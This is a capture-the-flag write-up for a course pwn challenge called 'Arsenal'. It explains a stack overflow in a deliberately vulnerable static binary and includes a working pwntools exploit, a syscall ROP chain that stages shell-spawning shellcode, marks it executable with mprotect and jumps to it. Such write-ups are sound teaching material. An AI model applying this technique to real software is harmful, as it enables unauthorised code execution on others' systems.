# Arsenal

**Category:** pwn / syscall ROP chain (self-contained, no libc) · **Course:** Offensive Security (PoliTo)

## Challenge

No `system()`, no `/bin/sh` string, no libc-leak infrastructure — just raw `pop rdi/rsi/rdx/rax; ret` and `syscall; ret` gadgets, plus a writable `.bss` array (`armory`) to stage data in. The binary is statically linked.

## Vulnerability

64-byte buffer, `read(..., 512)`, no canary. The interesting part isn't finding the bug, it's building a syscall chain entirely out of gadgets already present in the binary.

## Exploitation

Two raw syscalls chained back to back, then a jump into the staged shellcode:

1. `read(0, armory, len(shell))` — a second `read()`, driven from the ROP chain, writes `shellcraft.sh()` into the writable `armory` buffer (the bytes are sent right after the payload).
2. `mprotect(page_of(armory), 0x1000, 7)` — marks that page `RWX`.
3. Return into `armory` to run the shellcode.

Each syscall is assembled by popping `rax`/`rdi`/`rsi`/`rdx` individually before hitting a `syscall; ret` gadget — no shellcode is injected via the overflow itself; the chain is pure ROP that stages and then executes the shellcode.

As in `solve.py` (`rdi/rsi/rdx/rax/syscall/ret` are the `elf.sym.*` gadgets):

```python
offset = 72
shell  = asm(shellcraft.sh())
armory = elf.sym['armory']
page   = armory & ~0xfff

payload = flat(
    b"A" * offset,
    # read(0, armory, len(shell))
    p64(rax), p64(0),
    p64(rdi), p64(0),
    p64(rsi), p64(armory),
    p64(rdx), p64(len(shell)),
    p64(syscall),
    # mprotect(page, 0x1000, 7)
    p64(rax), p64(10),
    p64(rdi), p64(page),
    p64(rsi), p64(0x1000),
    p64(rdx), p64(7),
    p64(syscall), p64(armory),      # return into the staged shellcode
)
p.send(payload)
p.sendline(shell)                    # consumed by the staged read()
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie -static`: no canary, fixed addresses, statically linked)
- `arsenal` — compiled challenge binary
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
